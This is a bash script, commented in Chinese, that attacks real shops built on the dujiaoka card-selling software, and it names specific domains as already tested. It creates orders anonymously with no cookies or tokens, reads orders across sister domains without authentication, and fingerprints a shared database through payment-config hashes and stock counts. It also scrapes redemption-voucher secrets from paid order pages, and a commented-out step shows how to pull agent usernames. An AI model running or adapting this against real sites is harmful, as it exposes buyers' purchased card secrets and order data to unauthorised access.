#!/usr/bin/env bash
# dujiaoka 多域姊妹站「同一数据库 / 同一卡池」判定 + 跨域匿名读单
# 用法: bash dujiaoka_multidomain_shared_db.sh https://A https://B https://C [gid] [payway]
# 已实测: faka88.shop / faka89.shop / faka122.shop（同一后台同一 dujiaoka 库）
set -u
A="${1:?usage: $0 https://A https://B https://C [gid] [payway]}"
B="${2:?}"
C="${3:-}"
GID="${4:-26}"
PAYWAY="${5:-23}"
MAIL="${MAIL:-probe.$(date +%s)@mailinator.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
CURL=(curl -sk -A "$UA" --noproxy '*')

echo "=== 1) 在 A 域匿名建单（零 Cookie、零 _token）==="
"${CURL[@]}" -D hdr.txt -o body.txt -X POST "$A/create-order" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "gid=$GID&id=$GID&email=$MAIL&by_amount=1&payway=$PAYWAY"
SN=$(grep -ohE '/bill/[A-Z0-9]{16}' hdr.txt body.txt | head -1 | sed 's#/bill/##')
echo "order_sn=$SN  (302 Location 即判据，无 order_sn 则本路不通)"
[ -z "${SN:-}" ] && exit 1

echo "=== 2) 三个域分别零 Cookie 读同一单（核心判据）==="
for H in "$A" "$B" ${C:+"$C"}; do
  out="detail_$(echo "$H" | tr -cd 'a-zA-Z0-9').html"
  code=$("${CURL[@]}" -o "$out" -w '%{http_code} %{size_download}' "$H/detail-order-sn/$SN")
  echo "---- $H -> $code"
  grep -oE '订单号[^<]*|订单名称[^<]*|订单创建时间[^<]*|待支付|已支付|订单状态[^<]*' "$out" | head -6
done

echo "=== 3) 阴性对照（必须回「订单不存在」，否则是模板泛化）==="
"${CURL[@]}" "$B/detail-order-sn/ZZZZZZZZZZZZZZZZ" | grep -o '出现错误了哟\|订单不存在' | head -1

echo "=== 4) 同库旁证：静态指纹三域一致即同一部署同一库 ==="
for H in "$A" "$B" ${C:+"$C"}; do
  m=$("${CURL[@]}" "$H/payment-config" | md5sum | cut -d' ' -f1)
  s=$("${CURL[@]}" "$H/buy/$GID" | grep -oE '库存[^<]*|in_stock[^,}]*' | head -2 | tr '\n' ' ')
  echo "---- $H payment-config md5=$m  buy/$GID $s"
done
# 三域 /payment-config md5 全等 + /buy/<gid> 库存数字全等 = 同一 APP_KEY/同一库/同一卡池

echo "=== 5) 代理信息同源旁证（可选，一次即可）==="
# curl -sk --noproxy '*' -X POST "$A/api/get_daili_info" -d 'unique_id=<任一数字>'
# 三域返回同一 username 亦证明同一库

echo "=== 6) 回读：兑换凭证位置 ==="
# 已支付单在 /detail-order-sn/<sn> 的「兑换凭证」textarea 内直接渲染凭证 secret
# （未售卡不在订单里，只能通过已支付订单凭证反推卡池）
awk 'BEGIN{IGNORECASE=1} /<textarea[^>]*>/{f=1} f{print} /<\/textarea>/{if(f){f=0;print "----"}}' "detail_$(echo "$B" | tr -cd 'a-zA-Z0-9').html" | head -20